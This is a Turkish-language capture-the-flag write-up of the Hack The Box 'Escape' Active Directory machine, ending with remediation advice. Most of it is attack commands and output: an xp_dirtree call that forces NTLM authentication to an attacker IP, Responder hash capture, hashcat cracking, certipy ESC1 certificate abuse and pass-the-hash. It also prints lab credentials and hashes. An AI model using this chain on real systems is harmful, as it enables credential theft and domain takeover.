---
title: "Hack The Box — Escape Writeup"
date: "2026-12-08"
tags: ["Active Directory", "MSSQL", "NTLM Coercion", "Responder", "NetNTLMv2 Cracking", "AD CS ESC1", "Certipy", "Pass-the-Hash", "CRTP"]
excerpt: "Herkese açık bir SMB paylaşımında sızdırılan MSSQL kimlik bilgileriyle veritabanına bağlanılması, xp_dirtree ile SQL Server'ın saldırgan kontrolündeki bir paylaşıma NTLM kimlik doğrulaması yapmaya zorlanıp Responder ile servis hesabı hash'inin yakalanması, hash'in kırılmasıyla elde edilen erişimle sunucu log dosyasında bulunan ikinci bir kullanıcının düz metin parolasının ele geçirilmesi ve son olarak AD CS üzerindeki ESC1 zafiyeti istismar edilerek Administrator'a ait bir sertifika ile Domain Controller'da tam yönetici yetkisi kazanılması."
read: "15 dk"
---

## 1. Executive Summary

Bu değerlendirmede `sequel.htb` Active Directory ortamındaki `DC` (Domain Controller) sunucusuna karşı, kimlik doğrulaması gerektirmeyen bir **SMB paylaşımı** üzerinden başlanmış ve Domain Controller üzerinde **Administrator** yetkisi elde edilerek test tamamlanmıştır.

Saldırı zinciri, SMB üzerinde herkese açık `Public` paylaşımında bulunan bir PDF dokümanının (`SQL Server Procedures.pdf`) incelenmesiyle başlamıştır. Doküman, test/geliştirme amaçlı kullanılan bir **MSSQL** hesabının (`PublicUser`) kimlik bilgilerini "bonus" notu olarak açıkça paylaşmaktadır. Bu hesapla MSSQL sunucusuna bağlanılmış; `xp_dirtree` genişletilmiş saklı yordamı kullanılarak SQL Server servis hesabının, saldırgan kontrolündeki bir SMB paylaşımına **NTLM kimlik doğrulaması** yapması sağlanmış ve **Responder** ile bu kimlik doğrulama girişimi yakalanmıştır. Elde edilen NetNTLMv2 hash'i `hashcat` ile kırılarak **`sql_svc`** servis hesabının düz metin parolası elde edilmiştir.

`sql_svc` hesabıyla WinRM üzerinden erişim sağlanmış; sunucu üzerindeki **SQL Server hata log dosyasında (`ERRORLOG.BAK`)**, başarısız bir giriş denemesine ait **düz metin parola** (CWE-532 — Hassas Bilginin Log Dosyasına Yazılması) bulunmuş ve bu parolanın `ryan.cooper` kullanıcısına ait olduğu doğrulanmıştır (User Flag). `ryan.cooper` kimlik bilgileriyle yapılan AD CS (Active Directory Certificate Services) taramasında **ESC1** zafiyetine açık bir sertifika şablonu (`UserAuthentication`) tespit edilmiş; bu şablon tüm **Domain Users**'a enroll izni verdiğinden, `Administrator` kimliğine ait bir sertifika talep edilmiş ve bu sertifika ile elde edilen NT hash'i kullanılarak Domain Controller'a **Pass-the-Hash** ile tam yönetici erişimi sağlanmıştır (Root Flag).

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **bir dokümanda sızdırılmış kimlik bilgisi, denetimsiz bir SQL Server servis hesabı yapılandırması, log dosyasına yazılan düz metin parola ve AD CS yanlış yapılandırması (ESC1)** üzerinden Domain Admin'e ulaşılmıştır.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC.sequel.htb` |
| IP | `10.129.228.253` |
| Domain | `sequel.htb` (NetBIOS: `sequel`) |
| Kritik Servisler | LDAP/AD CS (389/636/3268/3269), MSSQL (1433), SMB (445), WinRM (5985), Kerberos (88) |
| Başlangıç Erişimi | Yok (unauthenticated → SMB `Public` paylaşımı) |

---

## 3. Cyber Kill Chain Özeti

| # | Aşama | Ne Yapıldı | Detay |
|---|---|---|---|
| 1 | **Keşif (Reconnaissance)** | Nmap ile port taraması yapıldı; AD DC servisleri (LDAP, Kerberos) yanında **MSSQL (1433)** çalıştığı tespit edildi. SMB üzerinde **Null Auth: True** ve `guest` ile erişilebilen `Public` paylaşımı bulundu. | §5.1 – §5.2 |
| 2 | **Bilgi Sızıntısı (Information Disclosure)** | `Public` paylaşımındaki bir PDF dokümanı (`SQL Server Procedures.pdf`), "yeni başlayanlar" için bir MSSQL kullanıcısının (`PublicUser`) kimlik bilgilerini açıkça paylaşıyordu. | §5.2 |
| 3 | **Kimlik Bilgisi Erişimi (Credential Access)** | `PublicUser` ile MSSQL'e bağlanıldı; `xp_dirtree` kullanılarak SQL Server servis hesabı, saldırgan makinesine (Responder) NTLM kimlik doğrulaması yapmaya zorlandı. Yakalanan NetNTLMv2 hash'i kırılarak **`sql_svc`** servis hesabının parolası elde edildi. | §5.3 – §5.5 |
| 4 | **İlk Erişim ve Yanal Hareket (Initial Access & Lateral Movement)** | `sql_svc` ile WinRM üzerinden kabuk alındı; SQL Server'ın hata log dosyasında (`ERRORLOG.BAK`) düz metin olarak sızmış **`ryan.cooper`** parolası bulundu ve bu kullanıcıya geçildi (User Flag). | §5.6 – §5.7 |
| 5 | **Yetki Yükseltme (Privilege Escalation)** | `ryan.cooper` ile yapılan AD CS taramasında **ESC1** zafiyetine açık `UserAuthentication` şablonu bulundu; bu şablon istismar edilerek `Administrator` kimliğine ait bir sertifika talep edildi. | §5.8 – §5.9 |
| 6 | **Final (Actions on Objectives)** | Kerberos saat senkronizasyon sorunu giderildikten sonra sertifika üzerinden `Administrator`'ın NT hash'i elde edildi ve Pass-the-Hash ile Domain Controller'da SYSTEM-eşdeğeri erişim sağlandı (Root Flag). | §5.10 – §5.11 |

---

## 4. Attack Narrative (Saldırı Zinciri Diyagramı)

```text
[nmap] → DC tespit edildi: LDAP/Kerberos (AD) + MSSQL (1433) + SMB (445, Null Auth: True)
      │
      ▼
[SMB guest] → Public paylaşımı (READ) → "SQL Server Procedures.pdf"
      │ PDF içinde: PublicUser / GuestUserCantWrite1 (MSSQL kimlik bilgisi)
      ▼
[impacket-mssqlclient — PublicUser] → sınırlı erişim, sa/db_owner değil
      │ EXEC xp_dirtree '\\<saldırgan-ip>\share'
      ▼
[Responder — NTLMv2-SSP] → sql_svc servis hesabının hash'i yakalandı
      │
      ▼
[hashcat -m 5600, rockyou.txt] → sql_svc:REGGIE1234ronnie
      │
      ▼
[evil-winrm — sql_svc] → C:\SQLServer\Logs\ERRORLOG.BAK
      │ düz metin görünen başarısız giriş: ryan.cooper / NuclearMosquito3
      ▼
[evil-winrm — ryan.cooper] → USER FLAG
      │ certipy-ad find -vulnerable
      ▼
[ESC1 — "UserAuthentication" şablonu, Enroll: Domain Users]
      │
      ▼
[certipy-ad req — Administrator@sequel.htb] → administrator.pfx
      │ KRB_AP_ERR_SKEW (saat senkron değil) → ntpdate ile düzeltildi
      ▼
[certipy-ad auth] → Administrator NT hash elde edildi
      │
      ▼
[evil-winrm — Administrator (Pass-the-Hash)] → ROOT FLAG
```

---

## 5. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 5.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.228.253 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb)
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info:
|   Target_Name: sequel
|   NetBIOS_Computer_Name: DC
|   DNS_Computer_Name: dc.sequel.htb
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Gözlem:** Standart bir Domain Controller'da beklenmeyen bir servis dikkat çekiyor: **`1433/tcp` — MSSQL Server**. `ms-sql-ntlm-info` çıktısı, bu SQL Server örneğinin doğrudan **DC üzerinde** barındırıldığını (`NetBIOS_Computer_Name: DC`) gösteriyor — bu tek başına ciddi bir mimari zafiyet, çünkü DC üzerinde çalışan bir servis hesabının ele geçirilmesi doğrudan domain'in çekirdeğine temas ediyor.

```bash
nxc smb 10.129.228.253 --generate-hosts-file hosts
echo "10.129.228.253 DC DC.sequel.htb sequel.htb" >> /etc/hosts
```

---

### 5.2 Bulgu #1 — SMB Null/Guest Erişimi ve Public Paylaşımında Sızdırılmış MSSQL Kimlik Bilgisi (CWE-200)

```bash
nxc smb 10.129.228.253 -u 'guest' -p '' --shares
```
```text
SMB         10.129.228.253  445    DC               [+] sequel.htb\guest:
SMB         10.129.228.253  445    DC               Share           Permissions     Remark
SMB         10.129.228.253  445    DC               -----           -----------     ------
SMB         10.129.228.253  445    DC               ADMIN$                          Remote Admin
SMB         10.129.228.253  445    DC               C$                              Default share
SMB         10.129.228.253  445    DC               IPC$            READ            Remote IPC
SMB         10.129.228.253  445    DC               NETLOGON                        Logon server share
SMB         10.129.228.253  445    DC               Public          READ
SMB         10.129.228.253  445    DC               SYSVOL                          Logon server share
```

**Neden `Public` paylaşımı dikkat çekici:** Standart olmayan, özel olarak açılmış bir paylaşım — isim olarak zaten içeriğinin genel kullanıcılara yönelik olduğunu ima ediyor.

```bash
smbclient -N //10.129.228.253/Public
```
```text
smb: \> ls
  SQL Server Procedures.pdf           A    49551

smb: \> mget *
```

```bash
pdftotext "SQL Server Procedures.pdf" - | less
```

Dokümanın sonunda bir **"Bonus"** bölümü bulundu:

> *"For new hired and those that are still waiting their users to be created and perms assigned, can sneak a peek at the Database with user PublicUser and password GuestUserCantWrite1."*

**Etki:** Bir iç prosedür dokümanı, test amaçlı dahi olsa bir MSSQL kimlik bilgisini düz metin olarak barındırıyor:

| Kullanıcı Adı | Parola |
|---|---|
| `PublicUser` | `GuestUserCantWrite1` |

---

### 5.3 Bulgu #2 — MSSQL'e Bağlanma ve Sınırlı Erişim Keşfi

```bash
impacket-mssqlclient sequel.htb/PublicUser:'GuestUserCantWrite1'@10.129.228.253
```
```text
[*] Encryption required, switching to TLS
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
SQL (PublicUser  guest@master)> SELECT SYSTEM_USER;
PublicUser
SQL (PublicUser  guest@master)> SELECT name FROM sys.databases WHERE HAS_DBACCESS(name) = 1;
master
tempdb
msdb
```

**Neden önemli:** `PublicUser`, `master` ve `msdb` gibi sistem veritabanlarına erişebiliyor ancak kullanıcı tanımlı bir tablo (`users` vb.) bulunamadı — yani bu hesap üzerinden doğrudan hassas veri çalınamıyor. Bu noktada hedef, veri çalmaktan **MSSQL'in sunduğu genişletilmiş saklı yordamlar (extended stored procedures) üzerinden kimlik bilgisi/erişim elde etmeye** kaydı.

---

### 5.4 Bulgu #3 — xp_dirtree ile NTLM Coercion ve Responder ile Hash Yakalama (CWE-294)

MSSQL'in `xp_dirtree` genişletilmiş saklı yordamı, SQL Server servis hesabının bir UNC yoluna (`\\IP\paylaşım`) erişmeye çalışmasına neden olur. Hedef yol saldırgan makinesine işaret ederse, SQL Server servis hesabı bu sahte SMB sunucusuna **NTLM ile kimlik doğrulamaya** çalışır.

**Adım 1 — Kali'de Responder'ı dinlemeye al:**

```bash
sudo responder -I tun0 -v
```

**Adım 2 — MSSQL oturumundan saldırgan paylaşımına yönlendir:**

```sql
EXEC master..xp_dirtree '\\10.10.14.24\share';
```

**Adım 3 — Responder'da yakalanan NetNTLMv2 hash'i:**

```text
[SMB] NTLMv2-SSP Client   : 10.129.228.253
[SMB] NTLMv2-SSP Username : sequel\sql_svc
[SMB] NTLMv2-SSP Hash     : sql_svc::sequel:9ee1e588a83368db:A3157F52E4D7CAEBEDC7B303B4B31F37:0101000000000000...
```

**Neden bu kritik:** `xp_dirtree`, veritabanı sahipliği olmayan düşük ayrıcalıklı bir kullanıcı tarafından dahi çalıştırılabilen, ağ erişimi gerektiren bir fonksiyon. SQL Server'ın **hizmet hesabı bağlamında** dışarıya UNC isteği göndermesi, saldırgana kimlik doğrulama materyalini (NetNTLMv2 hash) pasif bir şekilde teslim ediyor.

---

### 5.5 Bulgu #4 — NetNTLMv2 Hash Kırılması (Hashcat)

```bash
echo 'sql_svc::sequel:9ee1e588a83368db:A3157F52E4D7CAEBEDC7B303B4B31F37:0101000000000000...' > sql_svc_hash.txt
hashcat -m 5600 sql_svc_hash.txt /usr/share/wordlists/rockyou.txt
```

```text
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
SQL_SVC::sequel:9ee1e588a83368db:a3157f52e4d7caebed...:REGGIE1234ronnie
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

**Etki:** `sql_svc` servis hesabının parolası, `rockyou.txt` sözlüğünde yer alan ve nispeten zayıf olan **`REGGIE1234ronnie`** olarak elde edildi.

```bash
nxc smb 10.129.228.253 -u 'sql_svc' -p 'REGGIE1234ronnie'
nxc winrm 10.129.228.253 -u 'sql_svc' -p 'REGGIE1234ronnie'
```
```text
SMB         10.129.228.253  445    DC               [+] sequel.htb\sql_svc:REGGIE1234ronnie
WINRM       10.129.228.253  5985   DC               [+] sequel.htb\sql_svc:REGGIE1234ronnie (Pwn3d!)
```

---

### 5.6 Bulgu #5 — SQL Server Hata Log Dosyasında Düz Metin Parola Sızıntısı (CWE-532)

```bash
evil-winrm -i 10.129.228.253 -u 'sql_svc' -p 'REGGIE1234ronnie'
```

```text
*Evil-WinRM* PS C:\> cd SQLServer\Logs
*Evil-WinRM* PS C:\SQLServer\Logs> ls

-a----         2/7/2023   8:06 AM          27608 ERRORLOG.BAK

*Evil-WinRM* PS C:\SQLServer\Logs> type ERRORLOG.BAK
```
```text
2022-11-18 13:43:07.44 Logon       Error: 18456, Severity: 14, State: 8.
2022-11-18 13:43:07.44 Logon       Logon failed for user 'sequel.htb\Ryan.Cooper'. Reason: Password did not match that for the login provided. [CLIENT: 127.0.0.1]
2022-11-18 13:43:07.48 Logon       Error: 18456, Severity: 14, State: 8.
2022-11-18 13:43:07.48 Logon       Logon failed for user 'NuclearMosquito3'. Reason: Password did not match that for the login provided. [CLIENT: 127.0.0.1]
```

**Neden bu kritik:** SQL Server'ın hata log dosyası, başarısız bir SQL Authentication girişimini kaydederken, girilen **parolayı kullanıcı adı alanına kaydırarak düz metin olarak** loglamış (klasik bir "parolayı yanlışlıkla kullanıcı adı kutusuna yazma" senaryosu — SQL Server bunu ayrı bir "kullanıcı adı" girişimi olarak algılayıp logluyor). Bu, `ryan.cooper`'ın gerçek parolasının **`NuclearMosquito3`** olduğunu ortaya koyuyor.

---

### 5.7 İlk Erişim ve User Flag (ryan.cooper)

```bash
nxc smb 10.129.228.253 -u 'ryan.cooper' -p 'NuclearMosquito3'
nxc winrm 10.129.228.253 -u 'ryan.cooper' -p 'NuclearMosquito3'
```
```text
SMB         10.129.228.253  445    DC               [+] sequel.htb\ryan.cooper:NuclearMosquito3
WINRM       10.129.228.253  5985   DC               [+] sequel.htb\ryan.cooper:NuclearMosquito3 (Pwn3d!)
```

```bash
evil-winrm -i 10.129.228.253 -u 'ryan.cooper' -p 'NuclearMosquito3'
```
```text
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Desktop> ls
-ar---        12/8/2026  11:37 AM             34 user.txt

*Evil-WinRM* PS C:\Users\Ryan.Cooper\Desktop> cat user.txt
a8157b1e57b0f49a99cda935e7221ed5
```

---

### 5.8 Bulgu #6 — AD CS Enumeration: ESC1 Zafiyeti

```bash
certipy-ad find -u 'ryan.cooper@sequel.htb' -p 'NuclearMosquito3' -dc-ip 10.129.228.253 -vulnerable -stdout
```

```text
Certificate Templates
  0
    Template Name                       : UserAuthentication
    Enabled                             : True
    Client Authentication               : True
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Requires Manager Approval           : False
    Permissions
      Enrollment Permissions
        Enrollment Rights               : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Domain Users
                                          SEQUEL.HTB\Enterprise Admins
    [+] User Enrollable Principals      : SEQUEL.HTB\Domain Users
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

**Neden bu kritik:** `UserAuthentication` şablonu klasik ESC1 koşullarının tamamını sağlıyor: `ENROLLEE_SUPPLIES_SUBJECT` bayrağı sayesinde talep eden kullanıcı CSR'nin SAN alanını kendisi belirleyebiliyor, `Client Authentication` EKU'su Kerberos kimlik doğrulamasına izin veriyor, yöneticisel onay gerekmiyor — **ve en kritik nokta**, enroll hakkının `Domain Users` gibi herkesi kapsayan geniş bir gruba verilmiş olması. `ryan.cooper` sıradan bir domain kullanıcısı olmasına rağmen bu şablona enroll edip SAN alanına istediği herhangi bir UPN'i (örn. `Administrator@sequel.htb`) yazabiliyor.

---

### 5.9 ESC1 İstismarı — Administrator Kimliğine Sertifika Talebi

```bash
certipy-ad req -u 'ryan.cooper@sequel.htb' -p 'NuclearMosquito3' \
  -ca sequel-DC-CA -template UserAuthentication \
  -upn Administrator@sequel.htb -dc-ip 10.129.228.253
```
```text
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@sequel.htb'
[*] Saving certificate and private key to 'administrator.pfx'
```

**Etki:** CA, `ENROLLEE_SUPPLIES_SUBJECT` bayrağına güvenerek talebi sorgusuzca onayladı; elimizde artık `Administrator`'ı temsil eden bir **`administrator.pfx`** var.

---

### 5.10 Kerberos Saat Senkronizasyonu ve NT Hash Elde Edilmesi

```bash
certipy-ad auth -pfx administrator.pfx -username Administrator -domain sequel.htb -dc-ip 10.129.228.253
```
```text
[-] Got error while trying to request TGT: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Neden bu hata oluştu:** Kerberos protokolü, replay saldırılarını önlemek için istemci ile KDC arasındaki saat farkının (varsayılan olarak) 5 dakikadan az olmasını zorunlu kılıyor. Kali makinesinin saati, hedef Domain Controller ile senkron değildi.

**Çözüm — Kali saatini DC ile senkronize et:**

```bash
sudo ntpdate 10.129.228.253
```

**Tekrar dene — başarılı:**

```bash
certipy-ad auth -pfx administrator.pfx -username Administrator -domain sequel.htb -dc-ip 10.129.228.253
```
```text
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:a52f78e4c751e5f5e17e1e9f3e58f4ee
```

**Neden PKINIT burada başarılı oluyor:** Authority/Job gibi örneklerin aksine, bu ortamda KDC'nin PKINIT pre-authentication desteği sorun çıkarmadı; tek engel saat senkronizasyonuydu — bu da certipy-ad'ın hem TGT hem de sertifikadan türetilen NT hash'i (U2U/PKINIT kanalıyla) doğrudan elde etmesine imkân tanıdı.

---

### 5.11 Root Flag (Pass-the-Hash)

Evil-WinRM'in `-H` parametresi yalnızca **NT hash** kısmını bekler; LM hash'in sabit/boş değerini (`aad3b435b51404eeaad3b435b51404ee:`) ayrıca eklemeye gerek yok:

```bash
evil-winrm -i 10.129.228.253 -u 'Administrator' -H 'a52f78e4c751e5f5e17e1e9f3e58f4ee'
```

```text
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls
-ar---        12/8/2026  11:37 AM             34 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
f52355a72ed68b67280e40f444d7857d
```

**Etki:** Sertifikadan türetilen NT hash ile doğrudan **Pass-the-Hash** yapılarak Domain Controller üzerinde tam `Administrator` erişimi elde edildi.

---

## 6. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | SMB `Public` paylaşımında sızdırılmış MSSQL kimlik bilgisi | `PublicUser` ile veritabanına ilk erişim |
| 2 | `xp_dirtree` ile NTLM coercion + Responder | `sql_svc` servis hesabının hash'inin yakalanması |
| 3 | Zayıf `sql_svc` parolası | `hashcat` ile düz metin parolanın kırılması |
| 4 | SQL Server hata log dosyasında düz metin parola | `ryan.cooper` kimlik bilgisinin ele geçirilmesi (User Flag) |
| 5 | AD CS ESC1 (`UserAuthentication` şablonu, Domain Users enroll) | `Administrator` kimliğine sahip sertifika üretimi |
| 6 | Sertifikadan türetilen NT hash + Pass-the-Hash | Domain Controller'da tam yönetici erişimi (Root Flag) |

**Genel Sonuç:** Zincirin başlangıcı (bir prosedür dokümanında unutulmuş test kimlik bilgisi) tek başına düşük risk taşısa da, MSSQL'in ağ erişimine izin veren fonksiyonları, zayıf bir servis hesabı parolası, log dosyasına yazılan düz metin kimlik bilgisi ve AD CS yanlış yapılandırması birleşince **tam Domain Compromise**'a kadar ilerledi.

---

## 7. Remediation / Mitigation Önerileri

1. **Doküman ve Paylaşım Hijyeni:** Prosedür dokümanları gibi dosyalar, içinde kimlik bilgisi (gerçek veya test amaçlı) barındırmamalı; `Public` gibi geniş erişimli SMB paylaşımları düzenli olarak denetlenmeli.
2. **MSSQL Sunucu Konumlandırması:** Bir SQL Server örneğinin (test amaçlı dahi olsa) doğrudan bir Domain Controller üzerinde barındırılması kesinlikle önlenmeli; SQL Server ayrı, izole bir üye sunucuda çalıştırılmalı.
3. **Genişletilmiş Saklı Yordamların Kısıtlanması:** `xp_dirtree`, `xp_fileexist`, `xp_subdirs` gibi dosya sistemi/ağ erişimi sağlayan genişletilmiş saklı yordamlar, gerekmiyorsa devre dışı bırakılmalı veya yalnızca güvenilir roller için yetkilendirilmeli; SQL Server servis hesabının giden SMB (445/139) trafiği ağ segmentasyonuyla kısıtlanmalı.
4. **Servis Hesabı Parola Politikası:** `sql_svc` gibi servis hesapları için uzun, rastgele ve rockyou tarzı sözlüklerde bulunmayan parolalar (gMSA kullanımı tercihen) zorunlu kılınmalı.
5. **Log Dosyası Hijyeni:** SQL Server hata loglarının başarısız kimlik doğrulama denemelerinde kullanıcı adı alanına yanlışlıkla girilen parolaları düz metin olarak kaydetmesi bilinen bir davranıştır; bu log dosyalarına erişim sıkı şekilde kısıtlanmalı ve personel, kullanıcı adı/parola alanlarını karıştırma konusunda eğitilmeli.
6. **ESC1 Şablon Düzeltmesi:** `UserAuthentication` şablonunda `ENROLLEE_SUPPLIES_SUBJECT` kaldırılmalı; `Domain Users` gibi geniş bir grubun `Client Authentication` EKU'suna sahip bir şablona enroll edebilmesi tamamen yeniden değerlendirilmeli — ideal olarak enroll hakları yalnızca ihtiyaç duyan belirli gruplara verilmeli.
7. **AD CS İzleme:** Olağan dışı UPN'ler (özellikle `Administrator` veya ayrıcalıklı hesaplar) için düzenli kullanıcılar tarafından yapılan sertifika talepleri (Event ID 4886/4887) gerçek zamanlı izlenmeli.

---

## 8. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `smbclient`, `pdftotext`, `impacket-mssqlclient`, `responder`, `hashcat`, `evil-winrm`, `certipy-ad`, `ntpdate`

### B. Flags

**User Flag:** `a8157b1e57b0f49a99cda935e7221ed5`
**Root Flag:** `f52355a72ed68b67280e40f444d7857d`
